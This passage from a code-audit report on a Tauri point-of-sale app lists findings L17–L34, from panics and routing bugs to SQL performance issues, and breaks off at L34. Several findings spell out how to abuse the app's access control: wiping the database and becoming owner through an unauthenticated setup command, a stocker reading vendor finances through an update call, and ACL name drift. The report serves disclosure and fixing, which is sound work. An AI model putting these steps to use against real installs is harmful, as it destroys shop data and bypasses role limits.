> Diffing the `invoke_handler![...]` list in lib.rs against COMMAND_ACL shows `cmd_update_apply` and `cmd_update_pending` are registered but absent from the table, while `update_check`, `update_apply`, `update_pending` are in the table but registered nowhere. The registered command `cmd_update_check` has its own ACL entry that is never consulted — the body authorizes `"update_check"`. Two concrete consequences. (1) A maintainer hardening the updater edits `commands.toml` to `cmd_update_apply = "owner"` (or adds the missing entry as owner); a stocker can still invoke it, because enforcement reads the untouched `update_apply = "stocker"` row. The `rbac_command_acl_matches_check_acl` drift test passes — it compares COMMAND_ACL to commands.toml and is blind to which string each command body actually passes. (2) The converse: a maintainer "fixes" the alias by changing the body to `authorize("cmd_update_apply")`; since that name is not in COMMAND_ACL, `authorize` takes the default-deny branch and every user — owner included — is refused, silently killing app updates with only a log warning. Today the live effect is that a stocker can trigger `cmd_update_apply`, which downloads and installs a new binary and restarts the app mid-shift.

**Evidence**

```
// src-tauri/src/commands/updater.rs:222-246
#[tauri::command]
pub async fn cmd_update_check(app: AppHandle, state: tauri::State<'_, AppState>) -> Result<UpdatePromptKind, AppError> {
    ipc_auth::authorize("update_check", state.inner())?;
    ...
#[tauri::command]
pub async fn cmd_update_apply(app: AppHandle, state: tauri::State<'_, AppState>) -> Result<(), AppError> {
    ipc_auth::authorize("update_apply", state.inner())?;
    ...
#[tauri::command]
pub fn cmd_update_pending(state: tauri::State<'_, AppState>) -> Result<UpdatePromptKind, AppError> {
    ipc_auth::authorize("update_pending", state.inner())?;

// commands.toml:217-221 — both the real names and the aliases are listed
```

**Suggested fix**

Change the three bodies to authorize their own registered names (`cmd_update_check`, `cmd_update_apply`, `cmd_update_pending`), add `cmd_update_apply`/`cmd_update_pending` to commands.toml with the intended roles, delete the three alias rows, and add a test that every name in `invoke_handler![...]` appears in COMMAND_ACL so an alias can never silently shadow a real entry again.


### L17. Restoring a corrupt or crafted .pkb1 backup panics: the envelope reader bounds argon2 t_cost and p_cost but not the lower end of m_cost

- **Where:** `src-tauri/src/backup/kdf.rs:26`
- **Dimension:** panics
- **Severity:** low *(raised as high, corrected by impact review)*

**Failure scenario**

> The comment is wrong for this call path: `backup.rs:342` calls `kdf::derive_backup_key_with_params(recovery_passphrase, &header.salt, header.argon2_m_cost_kib, header.argon2_t_cost, header.argon2_p_cost)` with values read verbatim from the user-supplied file header, not from constants. `Pkb1Header::read` validates both ends of the other two — `if argon2_t_cost == 0 || argon2_t_cost > 16` (envelope.rs:159) and `if argon2_p_cost == 0 || argon2_p_cost > 4` (envelope.rs:162) — but only the upper end of m_cost: `if argon2_m_cost_kib > MAX_ARGON2_M_COST_KIB` (envelope.rs:156). argon2's `Params::new` rejects `m_cost < 8` and `m_cost < 8 * p_cost`. So a .pkb1 whose m_cost field is zeroed by truncation/bit-rot, or set to 8 with p_cost 4, reaches `Params::new` -> `Err(MemoryTooLittle)` -> `panic!`. The owner picks a damaged backup in the restore dialog (`commands/backup.rs:372 restore`, also the first-launch restore at 406 and the scheduled test-restore at 555) and gets a hard panic in place of the `BackupError::InvalidEnvelope` the reader was built to return — during disaster recovery, which is the one moment the app must degrade gracefully.

**Evidence**

```
    let params = match params {
        Ok(p) => p,
        Err(e) => {
            // Params construction only fails for invalid numeric bounds, which
            // cannot happen with our compile-time constants.
            panic!("argon2 params invalid: {e}");
        }
    };
```

**Suggested fix**

Add the missing lower bound next to the other two in `Pkb1Header::read`: `if argon2_m_cost_kib < 8 || argon2_m_cost_kib < 8 * argon2_p_cost { return Err(BackupError::InvalidEnvelope("argon2 m_cost out of range")); }`, and make `derive_backup_key_with_params` return `Result` instead of panicking, since it is public and takes caller-supplied numbers.


### L18. The KDF self-heal in try_unlock can never fire for the installs its comment says it exists for

- **Where:** `src-tauri/src/security/pin_entry.rs:87`
- **Dimension:** pde

**Failure scenario**

> An install whose keywrap row was written with the 256 MiB parameters has stored.m_cost_kib = 262144 and target.m_cost_kib = 65536, so `stored.m_cost_kib < target.m_cost_kib` is false and `stored.t_cost < target.t_cost` is 3 < 3, also false. The branch is unreachable for exactly the case the comment names, so those installs keep paying a ~2 s Argon2 derivation per keywrap row on every unlock attempt — with three PDE rows that is a multi-second lock screen — and the migration the comment promises silently never happens. The condition as written only upgrades rows that are *lighter* than the target, which is the opposite of what the comment describes.

**Evidence**

```
// pin_entry.rs:79-87
    // Silently upgrade KDF params for the matched row if they are heavier than
    // the current target. This self-heals existing installs set up with 256 MiB
    // params without requiring a PIN-change flow.
    if let Some(ref result) = matched {
        if let Some(row) = rows.iter().find(|r| r.role == result.role) {
            let stored: KdfParams = serde_json::from_slice(&row.pin_params)
                .unwrap_or(KdfParams::PIN);
            let target = KdfParams::PIN;
            if stored.m_cost_kib < target.m_cost_kib || stored.t_cost < target.t_cost {

// crypto/kdf.rs:27-34
    pub const PIN: Self = Self { m_cost_kib: 64 * 1024, ... t_cost: 3, ... };
    pub const RECOVERY: Self = Self { m_cost_kib: 256 * 1024, ... t_cost: 3, ... };
```

**Suggested fix**

Decide which direction is intended and make the code say it. If the goal is to converge every row on KdfParams::PIN, compare for inequality (stored.m_cost_kib != target.m_cost_kib || stored.t_cost != target.t_cost); if the goal really is never to weaken a row, delete the block and its comment.


### L19. No code-splitting config: a 666 kB entry chunk and a 311 kB recharts chunk, with Vite explicitly warning about it

- **Where:** `vite.config.ts:38`
- **Dimension:** perf
- **Severity:** low *(raised as medium, corrected by impact review)*

**Failure scenario**

> There is no `build.rollupOptions` and no `manualChunks` anywhere in the file. I ran `pnpm build`: it emits `(!) Some chunks are larger than 500 kB after minification. Consider: Use build.rollupOptions.output.manualChunks to improve chunking`. The resulting `dist/assets/index-BpWaLYPq.js` is **666.21 kB** — that is the entry chunk, parsed and evaluated before the PIN screen can render, on top of the pre-window Rust startup work in the previous finding. Separately, `TopMetricsRow-Da65jXsa.js` is **311.01 kB** for a 2 kB source file: Rollup hoisted recharts there as the shared chunk between BusinessTab and InventoryTab, so opening the dashboard costs a 311 kB parse. Route-level `React.lazy` is already in place (src/App.tsx:50) and the heavy export libs are correctly dynamic (`jspdf.es.min` 389 kB and `spreadsheet` 494 kB are separate chunks reached only via `await import` in DownloadMenu.tsx:89,92) — the gap is that nothing splits vendor code out of the entry chunk.

**Evidence**

```
  build: {
    target: "esnext",
    minify: "esbuild",
    sourcemap: false,
  },
```

**Suggested fix**

Add `build.rollupOptions.output.manualChunks` splitting react/react-dom, @tanstack/*, and recharts into their own chunks. Recharts in particular should not sit in a chunk named after a 2 kB component; giving it its own entry also lets the two dashboard tabs share it without dragging it into whichever loads first.


### L20. A label job that fails partway leaves labels already on the roll, then downloads a PDF of the whole batch and marks it printed

- **Where:** `src/barcodes/useLabelBatch.ts:187`
- **Dimension:** print
- **Severity:** low *(raised as high, corrected by impact review)*

**Failure scenario**

> Stocker queues 40 labels at 4 per row. `buildTsplJobs` (labelJobs.ts:154-176) emits one `printRaw` call per strip — 10 jobs. The roll runs out during job 6: strips 1–5 (20 labels) are already physically printed and peeled. `ipc.printRaw` rejects, the `catch` swallows it to `console.warn`, and control falls into `downloadPdf()`, which builds a PDF of **all 40** labels and calls `markPrinted()`. The stocker is told "Direct thermal print unavailable on this platform — PDF downloaded instead", reloads the roll, prints the PDF, and the first 20 items end up with two barcode labels each — the exact condition that makes a scan at the POS counter ambiguous. Meanwhile `record_label_print` has logged 40 copies once, so the print history under-reports what was actually produced.

**Evidence**

```
// src/barcodes/useLabelBatch.ts:183-197
        const jobs = buildTsplJobs(
          batch.map((r) => r.label),
          cols, selectedSize.w, selectedSize.h, tsplConfig,
        );
        for (const bytes of jobs) await ipc.printRaw(defaultPrinterName, bytes);
        await markPrinted();
        setActionMsg(`Sent ${batch.length} label(s) to ${defaultPrinterName}.`);
        return;
      } catch (rawErr) {
        console.warn("TSPL raw print failed, falling back to PDF:", rawErr);
      }
    }

```

**Suggested fix**

Track the loop index and, on failure, stop: report `Printed N of M strips — printer error: <err>` and offer "resume from strip N+1" rather than silently restarting the whole batch as a PDF. Only call `markPrinted()` for strips that were actually acknowledged.


### L21. `cmd_list_printers` enforces owner in the ACL while its body declares a three-role policy that can never be observed

- **Where:** `src-tauri/src/commands/printers.rs:126`
- **Dimension:** print
- **Severity:** low *(raised as medium, corrected by impact review)*

**Failure scenario**

> `authorize` runs first and returns `Unauthorized` for anyone below Owner, so `require_role(&user, &[Owner, Cashier, Stocker])` on the next line is dead — it can only ever see an Owner. The two layers state contradictory policies about the same command and neither is annotated as subordinate. This has already produced the drift in finding 4: `src/lib/printer.ts:56` exposes `listPrinters()` as a general-purpose wrapper and `usePrintConfig` builds a stocker-facing printer flow on the sibling `getDefaultPrinter`, both written against the permissive policy the body advertises, both denied by the ACL that actually decides. The next developer who reads printers.rs and adds a cashier printer picker ships a screen that 403s on mount.

**Evidence**

```
// src-tauri/src/commands/printers.rs:125-127
    ipc_auth::authorize("cmd_list_printers", state.inner())?;
    let user = require_auth("cmd_list_printers", state.inner())?;
    require_role(&user, &[Role::Owner, Role::Cashier, Role::Stocker])?;

// src-tauri/src/security/ipc_auth.rs:792-795 (generated from /commands.toml:195)
    CommandAcl {
        name: "cmd_list_printers",
        min_role: Role::Owner,
    },

// ipc_auth.rs:968-970 — the gate is a rank compare, so Owner excludes the other two
            if role >= entry.min_role {
                Ok(())
```

**Suggested fix**

Delete the `require_role` line — `/commands.toml` is the documented single source of truth and `authorize` already enforced it — and if cashiers/stockers genuinely need the list (they do, for the label flow), change `commands.toml:195` to `stocker` rather than keeping a second policy in the body.


### L22. `src/lib/printer.ts` is a dead second copy of the entire printer IPC surface whose doc comments already describe behaviour the backend does not have

- **Where:** `src/lib/printer.ts:17`
- **Dimension:** print

**Failure scenario**

> All ten exported functions re-wrap the same commands as `src/shell/lib/ipc.ts:216-233`, and grep across `src/` finds no importer of any of them — every live call site (HardwareSettings.tsx:103, usePrintConfig.ts:115, useLabelBatch.ts:187, printOrDownload.ts:22, SalesPage.tsx:259, SaleDetailPage.tsx:63) goes through `shell/lib/ipc`. The file's own header instructs future work to import from it, so the next printer change gets made here and has no effect. Its Linux claim is already false: `discover_system_printers` returns an empty vec with a warning on Linux, it does not query CUPS — so the one piece of documentation that is followed is wrong.

**Evidence**

```
// src/lib/printer.ts:1-20
/**
 * Shared printer IPC wrappers.
 * ...
 * Both POS and domain slices should import from here
 * instead of shell/lib/ipc.ts to break the C→D dependency cycle.
 */
...
/** Discover system printers (Windows: Get-Printer, macOS: lpstat, Linux: cups). */
export async function discoverSystemPrinters(): Promise<DiscoveredPrinter[]> {
  return invokeRaw<DiscoveredPrinter[]>("discover_system_printers");
}

// src-tauri/src/commands/discover_printers.rs (discover_system_printers)
```

**Suggested fix**

Delete `src/lib/printer.ts`. If the C→D cycle it was meant to break is real, move the wrappers out of `shell/lib/ipc.ts` instead of duplicating them, and correct the platform comment to "Linux: unsupported".


### L23. `first_launch_setup` is a public IPC command that unconditionally deletes the live database and mints a new owner with the caller's PIN

- **Where:** `src-tauri/src/commands/recovery.rs:82`
- **Dimension:** rbac
- **Severity:** low *(raised as critical, corrected by impact review)*

**Failure scenario**

> The command is `public` in commands.toml:22, its handler contains no `authorize`/`require_auth` call, and it checks neither for an existing DB nor for an active session. Whether there is a live session or none at all, a caller who reaches the webview IPC — a stocker on the shared shop machine, or anyone sitting at the lock screen — invokes `first_launch_setup` with `{pin: "1234", passphrase: "paintshop2026", shop_name: "x", address: "", phone: "", gstin: null}`. Line 82 deletes `pkb.db`, `-wal`, `-shm`, the `.keystore` holding the wrapped DEK, and the PDE decoy DB. Setup then seeds a fresh DB whose sole owner has PIN 1234 and returns a live owner `Session`. Result in one call: every sale, purchase, customer ledger and stock movement is unrecoverable (the keystore holding the DEK is gone too, so even a file-level backup of pkb.db cannot be decrypted), and the caller is now owner. Because the wipe happens before any other work, even a call that later errors out is already total data loss. The only thing preventing this today is that the frontend shows the setup screen solely when `app_bootstrap` (auth/commands.rs:40-47) reports the DB file missing — pure hide-the-button gating, and `src/lib/security/acl.ts:34` even classifies the command as `stocker`-reachable.

**Evidence**

```
// src-tauri/src/commands/recovery.rs:206-213 (doc + signature)
/// ACL: `public` per commands.toml — intentionally unauthenticated; this is the
/// bootstrap path that creates the very first owner. It refuses to run once a
/// DB already exists.
#[tauri::command(rename_all = "snake_case")]
pub fn first_launch_setup<R: tauri::Runtime>(

// src-tauri/src/commands/recovery.rs:68-82 (the body it delegates to — no such refusal exists)
pub(crate) fn first_launch_setup_at_path(...) -> Result<Session, AppError> {
    log::info!("[SETUP] first_launch_setup_at_path called");
    if passphrase.len() < 12 { ... }
    ...
    // --- Wipe any leftover DB + sidecar from a previous attempt -----------
    wipe_existing_setup(db_path)?;
```

**Suggested fix**

Add the same guard `wipe_and_reset` already uses (auth/commands.rs:109-112, `if session.is_some() { return Err(Forbidden) }`) plus a hard refusal when the DB file exists: at the top of `first_launch_setup`, `if db_path.exists() { return Err(AppError::Forbidden("setup already completed".into())) }` and reject when `state.session` is `Some`. Keep `wipe_existing_setup` only for the stale-keystore path that `app_bootstrap` already owns.


### L24. Stocker reads vendor financial data it is explicitly denied, by calling `update_vendor` with a harmless patch and reading the echoed row

- **Where:** `src-tauri/src/commands/vendors.rs:210`
- **Dimension:** rbac
- **Severity:** low *(raised as high, corrected by impact review)*

**Failure scenario**

> A stocker enumerates vendor ids 1..N and calls `update_vendor(id, {notes: "-"})` for each. `require_role(&user, &[Role::Owner, Role::Stocker])` admits them; `patch.opening_balance` is `None` so the owner-only branch at vendors.rs:228 never fires and no privileged field is written; `sets` is non-empty so the `no fields to update` validation at :235 is not hit. The command returns the full `Vendor` including `opening_balance` (the payable the shop owes), `phone`, and `notes` — exactly the record `get_vendor` and `list_vendors` refuse to serve a stocker. The write side-effect is cosmetic, so the extraction is silent apart from a bumped `updated_at`. Net effect: the stocker-denies rule on vendor data is enforced on the read commands and unenforced on the write command that returns the same row.

**Evidence**

```
// src-tauri/src/commands/vendors.rs:174-175 — stocker is DENIED reading a vendor
    let user = require_auth("get_vendor", state.inner())?;
    require_role(&user, &[Role::Owner, Role::Cashier])?;

// src-tauri/src/commands/vendors.rs:138-139 — and denied listing them
    let user = require_auth("list_vendors", state.inner())?;
    require_role(&user, &[Role::Owner, Role::Cashier])?;

// src-tauri/src/commands/vendors.rs:209-210 — but ALLOWED to write
    let user = require_auth("update_vendor", state.inner())?;
    require_role(&user, &[Role::Owner, Role::Stocker])?;
...
// src-tauri/src/commands/vendors.rs:265-276 — and the write echoes the whole row back
        let mut stmt = tx.prepare(
```

**Suggested fix**

Return a role-stripped projection from `update_vendor` — mirror `items.rs`'s `fetch_item_stripped` pattern: zero `opening_balance` (and drop `phone`/`notes` if those are also cashier+ data) when `user.role != Role::Owner && user.role != Role::Cashier`. Alternatively return `Ok(())` and make the caller re-fetch via `get_vendor`, which already enforces the correct set.


### L25. Two App effects return before registering their work, and with stable deps they never re-run

- **Where:** `src/App.tsx:280`
- **Dimension:** react
- **Severity:** low *(raised as medium, corrected by impact review)*

**Failure scenario**

> `applyHashRedirect()` (lines 206-214) calls `window.location.replace(target)` for a hash-only URL, which rewrites the fragment without reloading the document. The bootstrap effect then returns before `shellIpc.appBootstrap()` is ever called, and its deps are zustand setters that never change identity, so the effect does not re-run after the hash settles. `phase` stays `"loading"` forever, which falls through the `phase !== "loading" && phase !== "unlocked"` guard at line 456 and renders the full AppShell with `session.user === null` and `role` defaulting to `"stocker"` — a shell that never resolves, with no lock screen and no error. The second effect has the identical shape: entering on `#/items/barcodes` redirects and returns, so `window.addEventListener("hashchange", onHash)` is never reached, and with `[]` deps it is never reattached — for the rest of the session every `setHash()` changes the URL while `tab`/`salesRoute`/`inwardRoute` stay frozen, so "New Sale", row clicks and Back buttons all appear to do nothing. Reachability caveat, verified: nothing in `src/` links to `#/pos*`, `#/sales-report` or `#/items/barcodes`, and although `restoreLastHash()` (line 150) reads `localStorage["pkb:lastHash"]`, `grep -rn "pkb:lastHash" src/` shows only the two readers and no writer — so today these are latent, triggered only by a hash surviving a reload or a restored window URL. They are reported because both are one-line fixes and the second is the exact mechanism that would make the app look frozen with no error in the log.

**Evidence**

```
  useEffect(() => {
    let cancelled = false;
    if (applyHashRedirect()) return;
    console.log("[BOOT] Calling app_bootstrap...");
...
  }, [setPhase, setSession]);

(same shape at lines 333-338:)
  useEffect(() => {
    if (typeof window === "undefined") return;
    if (window.location.hash === "#/items/barcodes") {
      window.location.replace("#/barcodes");
      return;
    }
```

**Suggested fix**

In the bootstrap effect, do the redirect and continue (or re-run on hash) rather than returning; in the routing effect, register the `hashchange` listener before the `#/items/barcodes` redirect check so the early return cannot skip it.


### L26. #/sales/edit/<nonexistent id> renders a blank "Edit FBill" form instead of a not-found page; onLoadFailed is never called for a missing sale

- **Where:** `src/pos/sales/useSaleDraft.ts:74`
- **Dimension:** routing
- **Severity:** low *(raised as high, corrected by impact review)*

**Failure scenario**

> Navigate to #/sales/edit/999999 (a deleted sale, a stale bookmark, or a hand-typed id). readSalesSubRoute (App.tsx:185-186) returns "edit"; App.tsx:645-646 extracts id=999999 and renders <SalesPage editSaleId={999999}>. useSaleDraft calls getSale(999999), which RESOLVES with null, so `if (cancelled || !sale) return;` takes the happy path and the .catch — the only place onLoadFailed (wired to onExit, App.tsx:653) is invoked — never runs. The user is left on a page titled "Edit FBill" (SalesPage.tsx:377) with a "Update FBill" save button (SalesPage.tsx:650), an empty cart, and no error at all. Every other detail route in the app handles this correctly — SaleDetailPage.tsx:42 sets `Sale #${id} not found.`, ReturnDetailPage.tsx:33-34, InwardDetailPage.tsx:44, FormulaDetailsPage.tsx:186 all render an EmptyState — the edit route is the sole outlier. If the user then adds lines and presses Update, SalesPage.tsx:162-164 fires editSale({ sale_id: 999999, ... }) against a sale that does not exist.

**Evidence**

```
// useSaleDraft.ts:71-106
  useEffect(() => {
    if (!editSaleId) return;
    let cancelled = false;
    getSale(editSaleId).then((sale) => {
      if (cancelled || !sale) return;      // <-- not-found silently swallowed
      setKind(sale.status as SaleKind);
      ...
    }).catch((e: unknown) => {
      if (cancelled) return;
      toast.error(extractError(e));
      onLoadFailed();                      // <-- only reached on a THROWN error
    });

```

**Suggested fix**

In useSaleDraft.ts:75, split the two cases: `if (cancelled) return; if (!sale) { toast.error(`Sale #${editSaleId} not found.`); onLoadFailed(); return; }`.


### L27. The dirty-form nav guard restores the hash by assignment instead of replace, so Back lands on a resurrected empty form

- **Where:** `src/App.tsx:347`
- **Dimension:** routing
- **Severity:** low *(raised as medium, corrected by impact review)*

**Failure scenario**

> History is [#/customers, #/sales/new] with the user on a dirty new-sale form. The user presses Back. The hash becomes #/customers, hashchange fires, isAnyFormDirty() is true, so the guard calls setHash("#/sales/new") — an assignment, which PUSHES from the current #/customers entry, destroying the forward entry and leaving [#/customers, #/sales/new']. The unsaved-changes modal opens; the user clicks Discard, which calls executeNav (App.tsx:987) and pushes again: [#/customers, #/sales/new', #/customers']. The user is now on Customers, but their Back button needs three presses to get back where one press used to go, and the first press lands on #/sales/new' — a freshly mounted, EMPTY new-sale form (the guard already cleared the dirty flag when SalesPage unmounted, useDirtyForm.ts:49-52), which looks to the cashier like their draft was wiped rather than like a stale history entry.

**Evidence**

```
// src/lib/navigate.ts:4-6 — setHash PUSHES a history entry
export function setHash(hash: string): void {
  window.location.hash = hash;
}

// App.tsx:342-350 — the guard restores the old hash with a push
        if (isAnyFormDirty()) {
          const targetHash = window.location.hash;
          const targetTab = readTab();
          suppressing = true;
          setHash(prevHash.current);        // <-- push, not replace
          setPendingNav({ tab: targetTab, hash: targetHash });

// App.tsx:435-438 — and so does the subsequent "Discard"
```

**Suggested fix**

Add a `replaceHash()` next to setHash in src/lib/navigate.ts that calls window.location.replace(hash), and use it at App.tsx:347 for the guard restore. The restore is an undo of a navigation, not a new one, so it must not create an entry.


### L28. restoreLastHash() is dead — nothing anywhere writes pkb:lastHash, so "resume where you left off" never happens

- **Where:** `src/App.tsx:150`
- **Dimension:** routing

**Failure scenario**

> `grep -rn "pkb:lastHash" src src-tauri` returns exactly four hits: the getItem and removeItem in App.tsx (lines 153, 156) and the identical pair in the dead src/shell/router.tsx (lines 21, 24). There is no setItem anywhere in the frontend or the Rust side. So localStorage.getItem("pkb:lastHash") is always null, the `if` never fires, and the app opens on the dashboard after every restart regardless of where the user was. The staff member who was mid-way through Inward on Friday reopens the app on Monday at the Dashboard, which is the same behaviour they would get with this function deleted.

**Evidence**

```
// App.tsx:148-159
// Restore hash from localStorage if the current hash is empty.
// Called once before React reads window.location.hash on startup.
function restoreLastHash(): void {
  if (typeof window === "undefined") return;
  if (window.location.hash) return; // already has a route
  const saved = localStorage.getItem("pkb:lastHash");
  if (saved && saved !== "#/" && saved !== "") {
    setHash(saved);
    localStorage.removeItem("pkb:lastHash");
  }
}
restoreLastHash();
```

**Suggested fix**

Either delete restoreLastHash (and its copy in router.tsx), or finish it: persist the hash in the hashchange handler at App.tsx:352, e.g. `localStorage.setItem("pkb:lastHash", window.location.hash)` right after `prevHash.current = window.location.hash`.


### L29. Malformed sale ids (#/sales/edit/abc, /-1, /1e9) silently render the Sales list while the address bar still shows the bad URL

- **Where:** `src/App.tsx:185`
- **Dimension:** routing

**Failure scenario**

> Open #/sales/edit/abc (or /-1, or /1e9 — the exponent form is the one a report-export or a copied JS value would produce). `/^#\/sales\/edit\/(\d+)$/` rejects all three, then `/^#\/sales\/(\d+)$/` also rejects them because of the "edit/" segment, so the function falls through to `return "list"` and App.tsx:607-615 renders the Sales list. There is no 404, no toast and no hash rewrite: the address bar keeps reading #/sales/edit/abc while the list is on screen. Bookmarking that state, or hitting Back to it, silently lands on a page that has nothing to do with the URL — and because the hash is unchanged, the app has no way to tell a genuine list visit from a failed deep link. readTab (App.tsx:166) compounds it: any hash beginning "#/sales" (including #/salesXYZ) selects the Sales tab.

**Evidence**

```
// App.tsx:178-190
function readSalesSubRoute(): "list" | "new" | ... | "edit" {
  const h = window.location.hash.split("?")[0];
  ...
  const editMatch = h.match(/^#\/sales\/edit\/(\d+)$/);
  if (editMatch) return "edit";
  const saleDetail = h.match(/^#\/sales\/(\d+)$/);
  if (saleDetail) return "sale-detail";
  return "list";
}
```

**Suggested fix**

Give readSalesSubRoute an explicit "not-found" return for hashes that start with #/sales/ but match no pattern, and render the existing EmptyState component for it (the same one SaleDetailPage.tsx:151 already uses) instead of falling back to "list".


### L30. day_close_v2 / day_close_lines / day_close_audit / cash_movement_categories are created on every install, referenced by no command, and abandon the FK discipline the rest of the schema keeps

- **Where:** `src-tauri/src/db/mod.rs:858`
- **Dimension:** schema
- **Severity:** low *(raised as medium, corrected by impact review)*

**Failure scenario**

> Because `day_close_v2.location_id` and `opened_by` carry no REFERENCES, the first code that writes these tables can insert a close row for a deleted location or a non-existent user and SQLite will accept it, while `day_close_lines.day_close_id … ON DELETE CASCADE` will happily cascade-delete those lines — the audit trail for a day close becomes deletable, unlike every other ledger table in this schema, which uses ON DELETE NO ACTION precisely to keep history. Until then the tables are pure schema surface that every DB carries, every backup copies, and every future reader has to distinguish from the real day_close.

**Evidence**

```
mod.rs:857-878
                    "CREATE TABLE day_close_v2 (\
                         id INTEGER PRIMARY KEY AUTOINCREMENT,\
                         business_day TEXT NOT NULL,\
                         location_id INTEGER NOT NULL,\
                         status TEXT NOT NULL DEFAULT 'open' CHECK (status IN ('open','submitted','amended','voided')),\
                         opened_by INTEGER NOT NULL,\
                         opened_at INTEGER NOT NULL,\
                         closed_by INTEGER,\
...
mod.rs:900 `created_by INTEGER NOT NULL,\` (day_close_lines) and mod.rs:921 `actor_user_id INTEGER NOT NULL,\` (day_close_audit) are likewise bare integers.

Compare the live day_close, schema_final.sql:709-710:
  location_id         INTEGER NOT NULL REFERENCES locations(id) ON DELETE NO ACTION,
```

**Suggested fix**

Either finish the cutover (move the day-close commands onto the v2 tables and drop the legacy table) or drop the four placeholder tables from the migration. If they stay, give location_id/opened_by/closed_by/created_by/actor_user_id/category_id proper REFERENCES and use ON DELETE NO ACTION for day_close_audit.


### L31. Partial index idx_sales_date filters on a sales.status value the CHECK constraint forbids

- **Where:** `src-tauri/src/db/schema_final.sql:1220`
- **Dimension:** schema

**Failure scenario**

> 'cancelled' cannot exist in `sales.status`, so the WHERE clause is a tautology and SQLite's query planner will only use this index for queries that repeat the literal predicate `status != 'cancelled'` — which no command does. The sales-list date sort therefore falls back to a scan while the index is still maintained on every sales INSERT/UPDATE. It also encodes a status value that the rest of the codebase no longer has, so a reader auditing the sale lifecycle finds a fourth state that does not exist.

**Evidence**

```
schema_final.sql:1220
CREATE INDEX IF NOT EXISTS idx_sales_date ON sales(date DESC) WHERE status != 'cancelled';

schema_final.sql:543-544
  status             TEXT    NOT NULL DEFAULT 'quotation'
                       CHECK(status IN ('quotation','final','fbill')),

The same statement is duplicated in the migration at mod.rs:987.
```

**Suggested fix**

Drop the predicate (`CREATE INDEX idx_sales_date ON sales(date DESC)`) in both schema_final.sql:1220 and mod.rs:987, or make it `WHERE status = 'final'` if only finalized bills need the date sort.


### L32. Paged sale-returns list issues two extra queries per returned row — up to 201 round trips for one page

- **Where:** `src-tauri/src/commands/sales/list.rs:183`
- **Dimension:** sql
- **Severity:** low *(raised as medium, corrected by impact review)*

**Failure scenario**

> `paged_query` returns the page of headers with one statement, then the loop re-enters SQLite twice per header — and each `row_to_sale_return` call re-`prepare`s both statements rather than reusing a cached one, so the SQL text is re-parsed 2N times as well. `limit` is clamped to `1..100` (list.rs:107), so a page sized at 100 costs 1 + 200 = 201 statement executions plus 200 prepares. The lines query additionally carries a per-row scalar subquery `i.id = (SELECT si.item_id FROM sale_items si WHERE si.id = sil.sale_item_id)` inside the join condition. Concretely: an owner opens Returns with page size 100 and each return averaging 4 lines -> 200 prepares, 200 executions, and 400 scalar-subquery lookups into `sale_items`, all to render a list view whose columns (`no`, `date`, `refund_total`) come entirely from the header row that was already fetched. The sibling `cmd_list_purchases_paged` (purchases.rs:655-689) solves the same shape correctly by returning `items: Vec::new()` for the list view.

**Evidence**

```
// commands/sales/list.rs:182-186
let mut out = Vec::with_capacity(headers.len());
for h in headers {
    out.push(row_to_sale_return(c, &h)?);
}
Ok(ListPage { rows: out, total })

// commands/sales/return_sale.rs:428-457 -- two prepares + two executions per call
pub(crate) fn row_to_sale_return(c: &rusqlite::Connection, header: &SaleReturnHeader) -> AppResult<SaleReturn> {
    let mut stmt = c.prepare(
        "SELECT sil.sale_item_id, ... FROM sale_return_lines sil
         LEFT JOIN items i ON i.id = (
             SELECT si.item_id FROM sale_items si WHERE si.id = sil.sale_item_id
         ) ... WHERE sil.sale_return_id = ?1 ORDER BY sil.id",
```

**Suggested fix**

Don't hydrate lines for the list view — the columns rendered don't use them. Either return the headers directly (matching `cmd_list_purchases_paged`), or, if lines are genuinely needed, fetch them in one pass with `WHERE sil.sale_return_id IN (...)` over the page's ids and group in Rust.


### L33. Formulas list computes two correlated subqueries over `sale_items` for every row on the page

- **Where:** `src-tauri/src/commands/formulas.rs:516`
- **Dimension:** sql
- **Severity:** low *(raised as medium, corrected by impact review)*

**Failure scenario**

> Both scalar subqueries correlate on `si.formula_id = f.id` and are evaluated once per output row. Each walks `idx_sale_items_formula_id` and then joins to `sales` to re-check `s.status = 'final'` — there is no index on `sale_items(formula_id)` that carries status, so every matching sale line requires a rowid lookup into `sales`. `PAGE_SIZE` is 50 (`src/domain/formulas/FormulasPage.tsx:32`), so 100 correlated aggregations run per page. Concretely: a shop with 400 formulas and 200,000 `sale_items` rows, where a popular formula has 3,000 lines — opening Formulas costs 50 x 2 correlated aggregations, each fanning out to thousands of `sales` rowid probes, for two columns that are informational only. The two subqueries are duplicated verbatim in `get_by_id` as well, so the detail page pays it again. Note this is the same expression whose aliases break sorting in finding #1 — fixing the sort makes this worse, because sorting by `sales_count` forces evaluation for every formula in the table, not just the 50 on the page.

**Evidence**

```
// commands/formulas.rs:513-524
let base_select =
    "SELECT f.id, f.id_code, f.name, f.with_base, f.retail_price_paise, f.is_active, \
            f.created_at, f.created_by, \
            (SELECT COUNT(*) FROM sale_items si JOIN sales s ON s.id = si.sale_id \
              WHERE si.formula_id = f.id AND s.status = 'final') AS sales_count, \
            (SELECT MAX(s.created_at) FROM sale_items si JOIN sales s ON s.id = si.sale_id \
              WHERE si.formula_id = f.id AND s.status = 'final') AS last_sold_at, \
            f.base_item_id, COALESCE(b.name || ' · ' || bi.name, bi.name) AS base_item_name \
     FROM formulas f \
     LEFT JOIN items bi ON bi.id = f.base_item_id \
     LEFT JOIN brands b ON b.id = bi.brand_id";
```

**Suggested fix**

Replace the per-row correlated subqueries with a single grouped join: `LEFT JOIN (SELECT si.formula_id, COUNT(*) AS sales_count, MAX(s.created_at) AS last_sold_at FROM sale_items si JOIN sales s ON s.id = si.sale_id WHERE s.status = 'final' GROUP BY si.formula_id) fs ON fs.formula_id = f.id`, selecting `COALESCE(fs.sales_count, 0)` and `fs.last_sold_at`. One aggregation pass instead of 2N, and the derived columns then sort without a table qualifier, which also resolves finding #1.


### L34. Converting a quotation to a final bill commits stock but never invalidates any stock view

- **Where:** `src/pos/sales/SalesPage.tsx:295`
- **Dimension:** state
- **Severity:** low *(raised as high, corrected by impact review)*
- **Corroborated:** DUP-QUOT — stock + txn + ux + state + arch all landed on convert_quotation

**Failure scenario**

